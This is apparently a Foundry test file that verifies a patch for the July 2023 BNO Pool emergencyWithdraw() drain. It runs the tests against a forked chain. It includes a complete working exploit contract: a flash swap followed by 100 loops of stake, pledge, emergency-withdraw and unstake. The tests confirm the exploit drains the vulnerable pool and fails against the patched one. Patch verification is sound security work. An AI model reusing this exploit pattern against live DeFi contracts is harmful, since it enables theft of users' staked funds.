// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the BNO Pool (July 2023) emergencyWithdraw() drain.
//
// The fix (patch/fix.diff): Pool.emergencyWithdraw() subtracts the refunded stake from
// poolInfo.stakeSupply and the caller's NFT boost from poolInfo.nftAddition, and zeroes
// userInfo.nftAddition together with allstake and rewardDebt. The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/Pool.sol) compiled with the
// on-chain contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2023-07-BNO_exp --match-path test/BNO_patch.sol -vv

interface IBNO {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface INFT {
    function transferFrom(address from, address to, uint256 tokenId) external;
    function approve(address to, uint256 tokenId) external;
    function ownerOf(uint256 tokenId) external view returns (address);
    function setApprovalForAll(address operator, bool approved) external;
}

interface IPair {
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}

interface IPoolFull {
    function emergencyWithdraw() external;
    function stakeNft(uint256[] memory tokenIds) external payable;
    function unstakeNft(uint256[] memory tokenIds) external payable;
    function pledge(uint256 _stakeAmount) external payable;
    function withdraw() external payable;
    function pendingFit(address) external view returns (uint256);
    function userInfo(address)
        external
        view
        returns (uint256 rewardDebt, uint256 allstake, uint256 nftAmount, uint256 nftAddition);
    function poolInfo()
        external
        view
        returns (
            uint256 startBlock,
            uint256 endBlock,
            uint256 stakeSupply,
            uint256 nftAddition,
            uint256 lastRewardBlock,
            uint256 accPerShare,
            uint256 nftWeights,
            uint256 maxNftAmount,
            uint256 nftSupply
        );
}

INFT constant NFT = INFT(0x8EE0C2709a34E9FDa43f2bD5179FA4c112bEd89A);
IBNO constant BNO = IBNO(0xa4dBc813F7E1bf5827859e278594B1E0Ec1F710F);
IPair constant PAIR = IPair(0x4B9c234779A3332b74DBaFf57559EC5b4cB078BD);
IPoolFull constant POOL = IPoolFull(0xdCA503449899d5649D32175a255A8835A03E4006);
address constant ATTACKER = 0xA6566574eDC60D7B2AdbacEdB71D5142cf2677fB;
address constant ATTACKER_CONTRACT = 0xD138b9a58D3e5f4be1CD5eC90B66310e241C13CD;

/// The DeFiHackLabs attack from test/BNO_exp.sol (testExploit + pancakeCall +
/// callEmergencyWithdraw), moved into its own contract so it can run against both versions.
contract BNOAttacker {
    function run() external payable {
        PAIR.swap(0, BNO.balanceOf(address(PAIR)) - 1, address(this), hex"00");
    }

    function pancakeCall(address, uint256, uint256, bytes calldata) external {
        BNO.approve(address(POOL), type(uint256).max);
        for (uint256 i; i < 100; i++) {
            callEmergencyWithdraw();
        }
        BNO.transfer(address(PAIR), 296_077 * 1e18);
    }

    function onERC721Received(address, address, uint256, bytes memory) external pure returns (bytes4) {
        return this.onERC721Received.selector;
    }

    function callEmergencyWithdraw() internal {
        NFT.approve(address(POOL), 13);
        NFT.approve(address(POOL), 14);
        uint256[] memory tokenIds = new uint256[](2);
        tokenIds[0] = 13;
        tokenIds[1] = 14;
        POOL.stakeNft{value: 0.008 ether}(tokenIds);
        POOL.pledge{value: 0.008 ether}(BNO.balanceOf(address(this)));
        POOL.emergencyWithdraw();
        POOL.unstakeNft{value: 0.008 ether}(tokenIds);
    }

    receive() external payable {}
}

contract BNOPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xdca503449899d5649d32175a255a8835a03e4006.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 30_056_629);
        vm.label(address(NFT), "NFT");
        vm.label(address(BNO), "BNO");
        vm.label(address(PAIR), "PancakePair");
        vm.label(address(POOL), "Pool");
    }

    function _applyPatch() internal {
        vm.etch(address(POOL), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _deployAttacker() internal returns (BNOAttacker attacker) {
        attacker = new BNOAttacker();
        // Same pre-attack setup as the PoC: move NFTs #13/#14 from the attacker EOA.
        vm.startPrank(ATTACKER_CONTRACT);
        NFT.transferFrom(ATTACKER, address(attacker), 13);
        NFT.transferFrom(ATTACKER, address(attacker), 14);
        vm.stopPrank();
        vm.deal(address(this), 3 ether);
    }

    /// The sparse fork dump (anvil_state.json) never captured Pool slots 18-20 (rePledgeRate,
    /// withdrawRate, rateAddress), which only the no-NFT fee path reads; the attack never does.
    /// Restore them to the verified constructor's values (3, 3, 0x9784...f50f; the dumped
    /// `wallet` slot still holds that same constructor address) so an honest no-NFT staker can
    /// be exercised.
    function _restoreFeeConfig() internal {
        vm.store(address(POOL), bytes32(uint256(18)), bytes32(uint256(3)));
        vm.store(address(POOL), bytes32(uint256(19)), bytes32(uint256(3)));
        vm.store(
            address(POOL), bytes32(uint256(20)), bytes32(uint256(uint160(0x978489611B7508E8515ee039d3F62612E128F50f)))
        );
    }

    function _stakeSupply() internal view returns (uint256 s) {
        (,, s,,,,,,) = POOL.poolInfo();
    }

    function _poolNftAddition() internal view returns (uint256 a) {
        (,,, a,,,,,) = POOL.poolInfo();
    }

    /// Control: the unpatched Pool is drained (same attack, same fork block).
    function test_vulnerable_exploitDrainsPool() public {
        BNOAttacker attacker = _deployAttacker();
        uint256 poolBefore = BNO.balanceOf(address(POOL));
        attacker.run{value: 3 ether}();
        uint256 profit = BNO.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker BNO profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: Pool BNO before", poolBefore, 18);
        emit log_named_decimal_uint("vulnerable: Pool BNO after", BNO.balanceOf(address(POOL)), 18);
        assertGt(profit, 700_000 ether, "vulnerable Pool should be drained");
    }

    /// The patched Pool: the 100 loops earn nothing, the flash swap cannot be repaid,
    /// the whole attack reverts and the pool keeps its BNO.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        BNOAttacker attacker = _deployAttacker();
        uint256 poolBefore = BNO.balanceOf(address(POOL));
        uint256 supplyBefore = _stakeSupply();
        vm.expectRevert(bytes("SafeMath: subtraction overflow"));
        attacker.run{value: 3 ether}();
        emit log_named_decimal_uint("patched: Pool BNO before", poolBefore, 18);
        emit log_named_decimal_uint("patched: Pool BNO after", BNO.balanceOf(address(POOL)), 18);
        assertEq(BNO.balanceOf(address(attacker)), 0, "attacker keeps no BNO");
        assertEq(BNO.balanceOf(address(POOL)), poolBefore, "pool treasury intact");
        assertEq(_stakeSupply(), supplyBefore, "stakeSupply unchanged");
    }

    /// Honest staker: pledge, earn and claim rewards, then use the emergency exit.
    /// The exit returns exactly the principal and removes the stake from stakeSupply.
    function test_patched_pledgeWithdrawAndEmergencyExit() public {
        _applyPatch();
        _restoreFeeConfig();
        address alice = makeAddr("alice");
        deal(address(BNO), alice, 10_000 ether);
        vm.deal(alice, 1 ether);

        uint256 supplyBefore = _stakeSupply();
        vm.startPrank(alice);
        BNO.approve(address(POOL), type(uint256).max);
        POOL.pledge{value: 0.008 ether}(10_000 ether);
        (, uint256 staked,,) = POOL.userInfo(alice);
        assertGt(staked, 0, "pledge recorded");
        assertEq(_stakeSupply(), supplyBefore + staked, "stakeSupply includes alice");

        vm.roll(block.number + 1_000);
        uint256 pending = POOL.pendingFit(alice);
        assertGt(pending, 0, "rewards accrue");
        uint256 balBefore = BNO.balanceOf(alice);
        POOL.withdraw{value: 0.008 ether}();
        assertGt(BNO.balanceOf(alice), balBefore, "rewards claimed");

        vm.roll(block.number + 100);
        balBefore = BNO.balanceOf(alice);
        POOL.emergencyWithdraw();
        vm.stopPrank();
        assertEq(BNO.balanceOf(alice), balBefore + staked, "principal returned");
        assertEq(_stakeSupply(), supplyBefore, "stake removed from stakeSupply");
        (uint256 debt, uint256 stake,, uint256 add) = POOL.userInfo(alice);
        assertEq(debt + stake + add, 0, "user record cleared");
        assertEq(POOL.pendingFit(alice), 0, "no reward left after the emergency exit");
    }

    /// NFT staker: the emergency exit removes the NFT boost from the pool total; the NFTs
    /// can still be unstaked afterwards, but they carry no reward.
    function test_patched_nftStakerEmergencyExitThenUnstake() public {
        _applyPatch();
        address bob = ATTACKER; // owns official NFTs #13 and #14 at the fork block
        deal(address(BNO), bob, 10_000 ether);
        vm.deal(bob, 1 ether);
        uint256[] memory ids = new uint256[](2);
        ids[0] = 13;
        ids[1] = 14;

        uint256 nftAddBefore = _poolNftAddition();
        uint256 supplyBefore = _stakeSupply();
        vm.startPrank(bob);
        NFT.setApprovalForAll(address(POOL), true);
        BNO.approve(address(POOL), type(uint256).max);
        POOL.stakeNft{value: 0.008 ether}(ids);
        POOL.pledge{value: 0.008 ether}(10_000 ether);
        (,, uint256 nfts, uint256 boost) = POOL.userInfo(bob);
        assertEq(nfts, 2);
        assertGt(boost, 0, "NFT boost applied");
        assertEq(_poolNftAddition(), nftAddBefore + boost);

        vm.roll(block.number + 500);
        POOL.emergencyWithdraw();
        assertEq(_poolNftAddition(), nftAddBefore, "boost removed from pool total");
        assertEq(_stakeSupply(), supplyBefore, "stake removed from stakeSupply");
        assertEq(POOL.pendingFit(bob), 0, "nothing left to earn");

        uint256 balBefore = BNO.balanceOf(bob);
        POOL.unstakeNft{value: 0.008 ether}(ids);
        vm.stopPrank();
        assertEq(NFT.ownerOf(13), bob, "NFT #13 returned");
        assertEq(NFT.ownerOf(14), bob, "NFT #14 returned");
        assertEq(BNO.balanceOf(bob), balBefore, "unstaking pays no phantom reward");
    }
}
